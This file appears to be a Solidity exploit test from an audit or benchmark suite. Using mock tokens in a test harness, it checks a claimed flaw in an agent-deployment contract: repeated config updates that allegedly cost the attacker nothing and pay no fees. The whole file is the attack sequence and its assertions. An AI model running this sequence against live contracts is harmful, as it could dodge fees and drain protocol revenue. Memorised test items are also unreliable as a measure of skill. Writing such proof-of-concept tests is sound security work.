// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L08b1b3_r4 is ExhibitHarness {
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address attacker = makeAddr("attacker");
    address worker = makeAddr("worker");

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // attacker creates its own agent (becomes deployment owner), paying create cost
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );

        // a worker picks up the request so status becomes Pickup
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, reqId);

        // attacker seeds a top-up credit
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1e18);

        uint256 feeBefore = mockToken.balanceOf(feeWallet);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // attacker repeatedly updates config, claiming costs are drained from credit only
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfig(address(mockToken), projectId, reqId, "cfg");
        }
        vm.stopPrank();

        uint256 feeGained = mockToken.balanceOf(feeWallet) - feeBefore;
        uint256 attackerPaid = attackerBefore - mockToken.balanceOf(attacker);

        // Claimed vulnerability: updates cost nothing (credit drained, no real tokens moved)
        assertTrue(attackerPaid == 0, "attacker paid real tokens");
        assertTrue(feeGained == 0, "fee wallet received tokens");
    }
}

